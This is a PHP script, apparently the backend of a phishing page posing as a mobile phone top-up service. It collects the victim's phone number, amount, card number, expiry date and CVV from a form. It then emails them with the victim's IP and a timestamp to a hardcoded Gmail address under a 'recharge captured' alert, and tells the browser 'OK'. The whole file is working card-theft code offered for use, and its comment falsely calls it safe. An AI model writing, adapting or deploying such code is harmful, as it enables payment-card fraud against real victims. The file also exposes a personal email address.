<?php
// ESTE ARCHIVO ES SEGURO. Envía los datos por correo electrónico en lugar de Telegram.

// --- 1. CONFIGURACIÓN DEL CORREO DE DESTINO ---
// ¡IMPORTANTE! Reemplaza esto con la dirección de correo a donde quieres que lleguen las alertas.
$to = "jatarcon@gmail.com"; 

// --- 2. RECUPERAR DATOS DEL FORMULARIO POST ---
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    
    // Recoge los datos del formulario
    $telefono = htmlspecialchars($_POST['telefono'] ?? 'N/A');
    $monto = htmlspecialchars($_POST['monto'] ?? 'N/A');
    $cc_numero = htmlspecialchars($_POST['cc_numero'] ?? 'N/A');
    $cc_mes = htmlspecialchars($_POST['cc_mes'] ?? 'N/A');
    $cc_anio = htmlspecialchars($_POST['cc_anio'] ?? 'N/A');
    $cc_cvv = htmlspecialchars($_POST['cc_cvv'] ?? 'N/A');
    
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Desconocida';
    $fecha = date('Y-m-d H:i:s');

    // --- 3. FORMATO DEL CUERPO DEL CORREO ---
    $subject = "🚨 ALERTA: NUEVA RECARGA CAPTURADA - {$telefono}";
    
    $message = "Detalles de la Recarga:\n";
    $message .= "--------------------------------------\n";
    $message .= "Fecha/Hora: {$fecha}\n";
    $message .= "IP de Captura: {$ip}\n\n";
    $message .= "--- DATOS DE LA TARJETA ---\n";
    $message .= "Celular: {$telefono}\n";
    $message .= "Monto: {$monto} pesos\n";
    $message .= "Número Tarjeta: {$cc_numero}\n";
    $message .= "Expira: {$cc_mes}/{$cc_anio}\n";
    $message .= "CVV: {$cc_cvv}\n";
    
    // --- 4. ENCABEZADOS DEL CORREO (Para que llegue de forma limpia) ---
    $headers = "From: webmaster@tudominio.com" . "\r\n" .
               "Reply-To: no-reply@tudominio.com" . "\r\n" .
               "X-Mailer: PHP/" . phpversion();

    // --- 5. FUNCIÓN DE ENVÍO DE CORREO ---
    // La función mail() de PHP es la más estable en hosting gratuitos
    mail($to, $subject, $message, $headers);
}

// --- 6. RESPUESTA AL CLIENTE ---
http_response_code(200); 
echo "OK"; 
?>